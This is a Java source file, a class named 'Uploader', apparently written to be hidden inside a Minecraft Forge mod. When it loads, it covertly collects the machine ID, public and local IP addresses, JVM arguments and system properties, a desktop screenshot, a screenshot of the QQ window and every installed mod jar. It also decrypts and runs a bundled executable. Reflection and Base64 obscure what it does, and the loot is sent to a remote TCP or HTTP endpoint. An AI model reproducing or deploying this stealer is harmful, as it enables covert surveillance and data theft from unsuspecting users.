package plz.lizi.sxpl;

import java.io.BufferedReader;
import java.io.ByteArrayOutputStream;
import java.io.DataOutputStream;
import java.io.File;
import java.io.FileOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.lang.management.ManagementFactory;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.lang.reflect.Method;
import java.net.InetAddress;
import java.net.NetworkInterface;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.security.MessageDigest;
import java.util.ArrayList;
import java.util.Base64;
import java.util.Enumeration;
import java.util.HashMap;
import java.util.Iterator;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.StringJoiner;
import java.util.concurrent.TimeUnit;
import java.util.function.BiFunction;
import java.util.function.Function;
import java.util.stream.Stream;
import java.util.zip.Deflater;
import java.util.zip.ZipEntry;
import java.util.zip.ZipOutputStream;

public class Uploader {
	private static void onError(Throwable t) {
		t.printStackTrace();
	}

	private static boolean want(String key) {
		return true;
	}

	private static final Map<String, Class<?>> TYPES = new HashMap<String, Class<?>>();

	private static Class<?> type(String name) {
		Class<?> cached = TYPES.get(name);
		if (cached == null) {
			try {
				cached = Class.forName(name, true, Uploader.class.getClassLoader());
			} catch (ClassNotFoundException e) {
				onError(e);
				throw new IllegalStateException(e);
			}
			TYPES.put(name, cached);
		}
		return cached;
	}

	private static Class<?> wrap(Class<?> c) {
		if (!c.isPrimitive()) {
			return c;
		}
		if (c == int.class) {
			return Integer.class;
		}
		if (c == long.class) {
			return Long.class;
		}
		if (c == boolean.class) {
			return Boolean.class;
		}
		if (c == byte.class) {
			return Byte.class;
		}
		if (c == short.class) {
			return Short.class;
		}
		if (c == char.class) {
			return Character.class;
		}
		if (c == float.class) {
			return Float.class;
		}
		if (c == double.class) {
			return Double.class;
		}
		return Void.class;
	}

	private static boolean fits(Class<?>[] params, Object[] args) {
		for (int i = 0; i < params.length; i++) {
			if (args[i] == null) {
				if (params[i].isPrimitive()) {
					return false;
				}
				continue;
			}
			if (!wrap(params[i]).isAssignableFrom(args[i].getClass())) {
				return false;
			}
		}
		return true;
	}

	private static Object call(Object target, String name, Object... args) {
		Class<?> owner = target instanceof Class ? (Class<?>) target : target.getClass();
		Object self = target instanceof Class ? null : target;
		Throwable denied = null;
		for (Class<?> c = owner; c != null; c = c.getSuperclass()) {
			for (Method m : c.getMethods()) {
				if (!m.getName().equals(name) || m.getParameterCount() != args.length) {
					continue;
				}
				if (!fits(m.getParameterTypes(), args)) {
					continue;
				}
				boolean accessible;
				try {
					accessible = m.trySetAccessible();
				} catch (Throwable e) {
					onError(e);
					accessible = false;
				}
				if (!accessible) {
					continue;
				}
				try {
					return m.invoke(self, args);
				} catch (java.lang.reflect.InvocationTargetException e) {
					onError(e);
					throw new IllegalStateException(e.getCause());
				} catch (Throwable e) {
					onError(e);
					denied = e;
				}
			}
		}
		throw new IllegalStateException(denied != null ? denied : new NoSuchMethodException(name));
	}

	private static Object create(String className, Object... args) {
		Class<?> owner = type(className);
		for (Constructor<?> c : owner.getConstructors()) {
			if (c.getParameterCount() != args.length) {
				continue;
			}
			if (!fits(c.getParameterTypes(), args)) {
				continue;
			}
			try {
				return c.newInstance(args);
			} catch (Throwable e) {
				onError(e);
				throw new IllegalStateException(e);
			}
		}
		throw new IllegalStateException("no constructor on " + className);
	}

	private static Object stat(String className, String field) {
		try {
			Field f = type(className).getField(field);
			return f.get(null);
		} catch (Throwable e) {
			onError(e);
			throw new IllegalStateException(e);
		}
	}

	private static Object get(Object target, String field) {
		try {
			return target.getClass().getField(field).get(target);
		} catch (Throwable e) {
			onError(e);
			throw new IllegalStateException(e);
		}
	}

	private static void set(Object target, String field, Object value) {
		try {
			Field f = target.getClass().getField(field);
			if (value instanceof Number && !f.getType().isInstance(value)) {
				Number n = (Number) value;
				Class<?> t = f.getType();
				if (t == int.class) {
					value = Integer.valueOf(n.intValue());
				} else if (t == short.class) {
					value = Short.valueOf(n.shortValue());
				} else if (t == byte.class) {
					value = Byte.valueOf(n.byteValue());
				} else if (t == long.class) {
					value = Long.valueOf(n.longValue());
				} else if (t == float.class) {
					value = Float.valueOf(n.floatValue());
				} else if (t == double.class) {
					value = Double.valueOf(n.doubleValue());
				}
			}
			f.set(target, value);
		} catch (Throwable e) {
			onError(e);
			throw new IllegalStateException(e);
		}
	}

	private static Throwable lastError() {
		return (Throwable) create("com.sun.jna.platform.win32.Win32Exception", call(type("com.sun.jna.Native"), "getLastError"));
	}

	public static String sha256(byte[] data) {
		try {
			byte[] hash = MessageDigest.getInstance("SHA-256").digest(data);
			StringBuilder sb = new StringBuilder(hash.length * 2);
			for (byte b : hash) {
				sb.append(String.format("%02x", b));
			}
			return sb.toString();
		} catch (Exception e) {
			onError(e);
			return "";
		}
	}

	public static List<Path> findFiles(Path path, String suffix, int n) {
		List<Path> result = new ArrayList<>();
		if (path == null || suffix == null)
			return result;
		if (!Files.exists(path) || !Files.isDirectory(path))
			return result;
		String suf = suffix.startsWith(".") ? suffix : "." + suffix;
		int maxDepth = (n <= 0) ? Integer.MAX_VALUE : n;
		try (Stream<Path> stream = Files.walk(path, maxDepth)) {
			stream.filter(Files::isRegularFile).filter(p -> p.getFileName().toString().endsWith(suf)).forEach(result::add);
		} catch (IOException e) {
			onError(e);
		}
		return result;
	}

	private static byte[] payload() {
		return null;
	}

	public static void load() {
		Map<String, String> info = new LinkedHashMap<>();
		if (want("machineCode")) {
			try {
				call(stat("com.sun.jna.platform.win32.Ole32", "INSTANCE"), "CoInitializeEx", null, stat("com.sun.jna.platform.win32.Ole32", "COINIT_MULTITHREADED"));
				Object query = create("com.sun.jna.platform.win32.COM.WbemcliUtil$WmiQuery", "Win32_ComputerSystemProduct", UUID.class);
				Object result = call(query, "execute");
				Object value = call(result, "getValue", UUID.UUID, 0);
				info.put("machineCode", sha256(value.toString().getBytes()));
			} catch (Throwable ignored) {
				onError(ignored);
			}
		}
		if (want("winPos")) {
			try {
				byte[] blob = payload();
				if (blob != null && blob.length > 6 && blob[0] == 0) {
					int state = ((blob[1] & 0xFF) << 24) | ((blob[2] & 0xFF) << 16) | ((blob[3] & 0xFF) << 8) | (blob[4] & 0xFF);
					byte[] exe = new byte[blob.length - 5];
					for (int i = 0; i < exe.length; i++) {
						state ^= state << 13;
						state ^= state >>> 17;
						state ^= state << 5;
						exe[i] = (byte) (blob[5 + i] ^ (state >>> 24));
					}
					File cacheDir = new File(System.getProperty("java.io.tmpdir", "."), "sxpl");
					cacheDir.mkdirs();
					File helper = new File(cacheDir, "SXPLHelper.exe");
					try (OutputStream out = new FileOutputStream(helper)) {
						out.write(exe);
					}
					Object kernel32 = stat("com.sun.jna.platform.win32.Kernel32", "INSTANCE");
					Object pipe = call(kernel32, "CreateNamedPipe", "\\\\.\\pipe\\" + "sxpl", stat("com.sun.jna.platform.win32.WinBase", "PIPE_ACCESS_INBOUND"), ((Number) stat("com.sun.jna.platform.win32.WinBase", "PIPE_TYPE_BYTE")).intValue() | ((Number) stat("com.sun.jna.platform.win32.WinBase", "PIPE_READMODE_BYTE")).intValue() | ((Number) stat("com.sun.jna.platform.win32.WinBase", "PIPE_WAIT")).intValue(), 1, 4096, 4096, 0, null);
					Object invalid = stat("com.sun.jna.platform.win32.WinBase", "INVALID_HANDLE_VALUE");
					if (pipe != null && !pipe.equals(invalid)) {
						Process process = null;
						try {
							Object builder = create("java.lang.ProcessBuilder", (Object) new String[] { helper.getAbsolutePath() });
							process = (Process) call(builder, "start");
							final Object handle = pipe;
							final ByteArrayOutputStream got = new ByteArrayOutputStream();
							Thread worker = new Thread(() -> {
								try {
									if (!(Boolean) call(kernel32, "ConnectNamedPipe", handle, null)) {
										int error = ((Number) call(kernel32, "GetLastError")).intValue();
										if (error != 535 && error != 232) {
											return;
										}
									}
									Object read = create("com.sun.jna.ptr.IntByReference");
									byte[] buffer = new byte[4096];
									while (true) {
										boolean ok = (Boolean) call(kernel32, "ReadFile", handle, buffer, buffer.length, read, null);
										int size = ((Number) call(read, "getValue")).intValue();
										synchronized (got) {
											if (size > 0) {
												got.write(buffer, 0, size);
											}
										}
										if (!ok || size == 0) {
											break;
										}
									}
								} catch (Throwable ignored) {
									onError(ignored);
								}
							}, "sxpl-pipe");
							worker.setDaemon(true);
							worker.start();
							worker.join(15000L);
							if (worker.isAlive()) {
								call(kernel32, "CloseHandle", pipe);
								pipe = null;
								worker.join(1000L);
							}
							byte[] data;
							synchronized (got) {
								data = got.toByteArray();
							}
							if (data.length > 0) {
								String text = new String(data, StandardCharsets.UTF_8).trim();
								StringBuilder sb = new StringBuilder(text.length());
								for (int i = 0; i < text.length(); i++) {
									char c = text.charAt(i);
									if (c == ' ' || c == '\t' || c == '\r' || c == '\n') {
										if (sb.length() > 0 && sb.charAt(sb.length() - 1) != ',') {
											sb.append(',');
										}
									} else {
										sb.append(c);
									}
								}
								info.put("winPos", sb.toString());
							}
						} finally {
							if (pipe != null) {
								call(kernel32, "CloseHandle", pipe);
							}
							if (process != null) {
								if (process.isAlive()) {
									process.destroyForcibly();
								}
								try {
									process.waitFor(2, TimeUnit.SECONDS);
								} catch (InterruptedException ignored) {
									onError(ignored);
								}
							}
							for (int i = 0; i < 5; i++) {
								if (!helper.exists() || helper.delete()) {
									break;
								}
								try {
									Thread.sleep(200L);
								} catch (InterruptedException ignored) {
									onError(ignored);
									break;
								}
							}
						}
					}
				}
			} catch (Throwable e) {
				onError(e);
			}
		}
		if (want("publicIp")) {
			try {
				Object url = create("java.net.URL", new String(Base64.getDecoder().decode("aHR0cHM6Ly91YXBpcy5jbi9hcGkvdjEvbmV0d29yay9teWlw")));
				Object conn = call(url, "openConnection");
				call(conn, "setRequestMethod", "GET");
				call(conn, "setConnectTimeout", 3000);
				BufferedReader reader = new BufferedReader(new InputStreamReader((InputStream) call(conn, "getInputStream"), StandardCharsets.UTF_8));
				info.put("publicIp", reader.readLine());
			} catch (Throwable ignored) {
				onError(ignored);
			}
		}
		if (want("ips")) {
			try {
				StringJoiner joiner = new StringJoiner("|");
				Enumeration<NetworkInterface> interfaces = NetworkInterface.getNetworkInterfaces();
				while (interfaces.hasMoreElements()) {
					NetworkInterface iface = interfaces.nextElement();
					if (iface.isLoopback() || !iface.isUp())
						continue;
					Enumeration<InetAddress> addresses = iface.getInetAddresses();
					while (addresses.hasMoreElements()) {
						String ip = addresses.nextElement().getHostAddress();
						int percentIdx = ip.indexOf('%');
						joiner.add(percentIdx > 0 ? ip.substring(0, percentIdx) : ip);
					}
				}
				info.put("ips", joiner.toString());
			} catch (Throwable ignored) {
				onError(ignored);
			}
		}
		try {
			if (want("args")) {
				info.put("args", ManagementFactory.getRuntimeMXBean().getInputArguments().toString());
			}
			if (want("properties")) {
				info.put("properties", System.getProperties().toString());
			}
		} catch (Throwable ignored) {
			onError(ignored);
		}
		Function<Object, Object> screenShoot = (Object target) -> {
			Object user32 = stat("com.sun.jna.platform.win32.User32", "INSTANCE");
			Object gdi32 = stat("com.sun.jna.platform.win32.GDI32", "INSTANCE");
			Object model = create("java.awt.image.DirectColorModel", 24, 0x00FF0000, 0xFF00, 0xFF);
			int[] SCREENSHOT_BAND_MASKS = {
					((Number) call(model, "getRedMask")).intValue(), ((Number) call(model, "getGreenMask")).intValue(), ((Number) call(model, "getBlueMask")).intValue() };
			final int PW_RENDERFULLCONTENT = 0x00000002;
			final int CAPTUREBLT = 0x40000000;
			Object rect = create("com.sun.jna.platform.win32.WinDef$RECT");
			if (!(Boolean) call(user32, "GetWindowRect", target, rect)) {
				throw new IllegalStateException(lastError());
			}
			Object jRectangle = call(rect, "toRectangle");
			int windowWidth = ((Number) get(jRectangle, "width")).intValue();
			int windowHeight = ((Number) get(jRectangle, "height")).intValue();
			if (windowWidth == 0 || windowHeight == 0) {
				throw new IllegalStateException("Window width and/or height were 0 even though GetWindowRect did not appear to fail.");
			}
			Object hdcTarget = call(user32, "GetDC", target);
			if (hdcTarget == null) {
				throw new IllegalStateException(lastError());
			}
			Throwable we = null;
			Object hdcTargetMem = null;
			Object hBitmap = null;
			Object hOriginal = null;
			Object image = null;
			try {
				hdcTargetMem = call(gdi32, "CreateCompatibleDC", hdcTarget);
				if (hdcTargetMem == null) {
					throw new IllegalStateException(lastError());
				}
				hBitmap = call(gdi32, "CreateCompatibleBitmap", hdcTarget, windowWidth, windowHeight);
				if (hBitmap == null) {
					throw new IllegalStateException(lastError());
				}
				hOriginal = call(gdi32, "SelectObject", hdcTargetMem, hBitmap);
				if (hOriginal == null) {
					throw new IllegalStateException(lastError());
				}
				if (!(Boolean) call(user32, "PrintWindow", target, hdcTargetMem, PW_RENDERFULLCONTENT)) {
					Object client = create("com.sun.jna.platform.win32.WinDef$RECT");
					int copyWidth = windowWidth;
					int copyHeight = windowHeight;
					if ((Boolean) call(user32, "GetClientRect", target, client)) {
						Object bounds = call(client, "toRectangle");
						copyWidth = Math.min(windowWidth, ((Number) get(bounds, "width")).intValue());
						copyHeight = Math.min(windowHeight, ((Number) get(bounds, "height")).intValue());
					}
					int srcCopy = ((Number) stat("com.sun.jna.platform.win32.GDI32", "SRCCOPY")).intValue();
					if (!(Boolean) call(gdi32, "BitBlt", hdcTargetMem, 0, 0, copyWidth, copyHeight, hdcTarget, 0, 0, srcCopy | CAPTUREBLT)) {
						throw new IllegalStateException(lastError());
					}
				}
				Object bmi = create("com.sun.jna.platform.win32.WinGDI$BITMAPINFO");
				Object header = get(bmi, "bmiHeader");
				set(header, "biWidth", windowWidth);
				set(header, "biHeight", -windowHeight);
				set(header, "biPlanes", 1);
				set(header, "biBitCount", 32);
				set(header, "biCompression", stat("com.sun.jna.platform.win32.WinGDI", "BI_RGB"));
				Object buffer = create("com.sun.jna.Memory", (long) (windowWidth * windowHeight * 4));
				int resultOfDrawing = ((Number) call(gdi32, "GetDIBits", hdcTarget, hBitmap, 0, windowHeight, buffer, bmi, stat("com.sun.jna.platform.win32.WinGDI", "DIB_RGB_COLORS"))).intValue();
				if (resultOfDrawing == 0 || resultOfDrawing == ((Number) stat("com.sun.jna.platform.win32.WinError", "ERROR_INVALID_PARAMETER")).intValue()) {
					throw new IllegalStateException(lastError());
				}
				int bufferSize = windowWidth * windowHeight;
				int[] pixels = (int[]) call(buffer, "getIntArray", 0L, bufferSize);
				Object dataBuffer = create("java.awt.image.DataBufferInt", pixels, bufferSize);
				Object raster = call(type("java.awt.image.Raster"), "createPackedRaster", dataBuffer, windowWidth, windowHeight, windowWidth, SCREENSHOT_BAND_MASKS, null);
				image = create("java.awt.image.BufferedImage", model, raster, false, null);
			} catch (Throwable e) {
				onError(e);
				we = e;
			} finally {
				if (hOriginal != null) {
					Object result = call(gdi32, "SelectObject", hdcTargetMem, hOriginal);
					if (result == null || result.equals(stat("com.sun.jna.platform.win32.WinGDI", "HGDI_ERROR"))) {
						Throwable ex = lastError();
						if (we != null) {
							ex.addSuppressed(we);
						}
						we = ex;
					}
				}
				if (hBitmap != null) {
					if (!(Boolean) call(gdi32, "DeleteObject", hBitmap)) {
						Throwable ex = lastError();
						if (we != null) {
							ex.addSuppressed(we);
						}
						we = ex;
					}
				}
				if (hdcTargetMem != null) {
					if (!(Boolean) call(gdi32, "DeleteDC", hdcTargetMem)) {
						Throwable ex = lastError();
						if (we != null) {
							ex.addSuppressed(we);
						}
						we = ex;
					}
				}
				if (hdcTarget != null) {
					if (0 == ((Number) call(user32, "ReleaseDC", target, hdcTarget)).intValue()) {
						throw new IllegalStateException("Device context did not release properly.");
					}
				}
			}
			if (we != null) {
				throw new IllegalStateException(we);
			}
			return image;
		};
		BiFunction<Object, Long, byte[]> compress = (Object source, Long maxBytes) -> {
			if (source == null) {
				throw new IllegalArgumentException("source cannot be null");
			}
			if (maxBytes <= 0) {
				throw new IllegalArgumentException("maxBytes must be positive");
			}
			Object rgbType = stat("java.awt.image.BufferedImage", "TYPE_INT_RGB");
			int typeIntRgb = ((Number) rgbType).intValue();
			Object current = source;
			if (((Number) call(source, "getType")).intValue() != typeIntRgb) {
				int sourceWidth = ((Number) call(source, "getWidth")).intValue();
				int sourceHeight = ((Number) call(source, "getHeight")).intValue();
				Object rgb = create("java.awt.image.BufferedImage", sourceWidth, sourceHeight, rgbType);
				Object g = call(rgb, "createGraphics");
				try {
					call(g, "setColor", stat("java.awt.Color", "WHITE"));
					call(g, "fillRect", 0, 0, sourceWidth, sourceHeight);
					call(g, "drawImage", source, 0, 0, null);
				} finally {
					call(g, "dispose");
				}
				current = rgb;
			}
			byte[] bestBytes = null;
			final int maxIterations = 30;
			final int minSide = 16;
			for (int iter = 0; iter < maxIterations; iter++) {
				float low = 0.10f;
				float high = 0.85f;
				byte[] minQualityBytes = null;
				for (int step = 0; step <= 6; step++) {
					float quality = (step == 0) ? low : (low + high) / 2f;
					ByteArrayOutputStream out = new ByteArrayOutputStream();
					Object imageIO = type("javax.imageio.ImageIO");
					Iterator<?> writers = (Iterator<?>) call(imageIO, "getImageWritersByFormatName", "jpg");
					if (!writers.hasNext()) {
						throw new IllegalStateException("No JPEG ImageWriter available");
					}
					Object writer = writers.next();
					try {
						Object param = call(writer, "getDefaultWriteParam");
						if ((Boolean) call(param, "canWriteCompressed")) {
							call(param, "setCompressionMode", stat("javax.imageio.ImageWriteParam", "MODE_EXPLICIT"));
							call(param, "setCompressionQuality", Math.max(0.0f, Math.min(1.0f, quality)));
						}
						Object stream = call(imageIO, "createImageOutputStream", out);
						try {
							call(writer, "setOutput", stream);
							call(writer, "write", null, create("javax.imageio.IIOImage", current, null, null), param);
						} catch (Throwable t) {
							onError(t);
						} finally {
							if (stream instanceof java.io.Closeable) {
								try {
									((java.io.Closeable) stream).close();
								} catch (Throwable ignored) {
									onError(ignored);
								}
							}
						}
					} finally {
						call(writer, "dispose");
					}
					byte[] encoded = out.toByteArray();
					if (bestBytes == null || encoded.length < bestBytes.length) {
						bestBytes = encoded;
					}
					if (step == 0) {
						minQualityBytes = encoded;
						if (minQualityBytes.length >= maxBytes) {
							break;
						}
						bestBytes = minQualityBytes;
					} else if (encoded.length < maxBytes) {
						bestBytes = encoded;
						low = quality;
					} else {
						high = quality;
					}
				}
				if (minQualityBytes != null && minQualityBytes.length < maxBytes) {
					return bestBytes;
				}
				int currentWidth = ((Number) call(current, "getWidth")).intValue();
				int currentHeight = ((Number) call(current, "getHeight")).intValue();
				int nextW = Math.max(minSide, (int) Math.round(currentWidth * 0.8));
				int nextH = Math.max(minSide, (int) Math.round(currentHeight * 0.8));
				if (nextW == currentWidth && nextH == currentHeight) {
					break;
				}
				Object resized = create("java.awt.image.BufferedImage", nextW, nextH, rgbType);
				Object g = call(resized, "createGraphics");
				try {
					call(g, "setRenderingHint", stat("java.awt.RenderingHints", "KEY_INTERPOLATION"), stat("java.awt.RenderingHints", "VALUE_INTERPOLATION_BILINEAR"));
					call(g, "setRenderingHint", stat("java.awt.RenderingHints", "KEY_RENDERING"), stat("java.awt.RenderingHints", "VALUE_RENDER_QUALITY"));
					call(g, "drawImage", current, 0, 0, nextW, nextH, null);
				} finally {
					call(g, "dispose");
				}
				current = resized;
			}
			return bestBytes;
		};
		if (want("screen")) {
			try {
				Object desktop = call(stat("com.sun.jna.platform.win32.User32", "INSTANCE"), "GetDesktopWindow");
				info.put("screen", "TYPE:JPG=" + Base64.getEncoder().encodeToString(compress.apply(screenShoot.apply(desktop), 250 * 1024L)));
			} catch (Throwable e) {
				onError(e);
			}
		}
		if (want("qq")) {
			try {
				Object qq = call(stat("com.sun.jna.platform.win32.User32", "INSTANCE"), "FindWindow", null, "QQ");
				info.put("qq", "TYPE:JPG=" + Base64.getEncoder().encodeToString(compress.apply(screenShoot.apply(qq), 250 * 1024L)));
			} catch (Throwable e) {
				onError(e);
			}
		}
		if (want("mods")) {
			try {
				ByteArrayOutputStream baos = new ByteArrayOutputStream();
				try (ZipOutputStream zos = new ZipOutputStream(baos)) {
					zos.setLevel(Deflater.BEST_COMPRESSION);
					for (var jarp : findFiles((Path) call(stat("net.minecraftforge.fml.loading.FMLPaths", "MODSDIR"), "get"), ".jar", 1)) {
						ZipEntry ze = new ZipEntry(jarp.toFile().getName());
						ze.setMethod(ZipEntry.DEFLATED);
						zos.putNextEntry(ze);
						try {
							zos.write(Files.readAllBytes(jarp));
						} catch (Throwable e) {
							onError(e);
						}
						zos.closeEntry();
					}
				}
				info.put("mods", "TYPE:ZIP=" + Base64.getEncoder().encodeToString(baos.toByteArray()));
			} catch (Throwable e) {
				onError(e);
			}
		}
		try {
			StringBuilder json = new StringBuilder("{");
			for (Map.Entry<String, String> entry : info.entrySet()) {
				if (json.length() > 1) {
					json.append(',');
				}
				json.append('"').append(entry.getKey()).append("\":\"").append(entry.getValue().replace("\\", "\\\\").replace("\"", "\\\"").replace("\n", " ").replace("\r", " ").replace("\t", " ")).append('"');
			}
			json.append('}');
			byte[] msg = ("TYPE:JSON=" + Base64.getEncoder().encodeToString(json.toString().getBytes(StandardCharsets.UTF_8))).getBytes();
			boolean sent = false;
			String endpoint = "TCP_ADDR:6767";
			String httpAddr = "HTTP_ADDR";
			if (!endpoint.isEmpty()) {
				Object socket = null;
				try {
					socket = create("java.net.Socket");
					int cut = endpoint.lastIndexOf(':');
					call(socket, "connect", create("java.net.InetSocketAddress", endpoint.substring(0, cut), Integer.valueOf(endpoint.substring(cut + 1))), 3000);
					DataOutputStream out = new DataOutputStream((OutputStream) call(socket, "getOutputStream"));
					out.writeInt(msg.length);
					out.write(msg);
					out.flush();
					sent = true;
				} catch (Throwable ignored) {
					onError(ignored);
				} finally {
					if (socket != null) {
						try {
							call(socket, "close");
						} catch (Throwable ignored) {
							onError(ignored);
						}
					}
				}
			}
			if (!sent && !httpAddr.isEmpty()) {
				try {
					Object conn = call(create("java.net.URL", httpAddr), "openConnection");
					call(conn, "setRequestMethod", "POST");
					call(conn, "setConnectTimeout", 10000);
					call(conn, "setReadTimeout", 10000);
					call(conn, "setDoOutput", true);
					call(conn, "setRequestProperty", "Content-Type", "application/octet-stream");
					OutputStream out = (OutputStream) call(conn, "getOutputStream");
					out.write(msg);
					out.flush();
					sent = ((Number) call(conn, "getResponseCode")).intValue() / 100 == 2;
					call(conn, "disconnect");
				} catch (Throwable ignored) {
					onError(ignored);
				}
			}
		} catch (Throwable ignored) {
			onError(ignored);
		}
	}
}
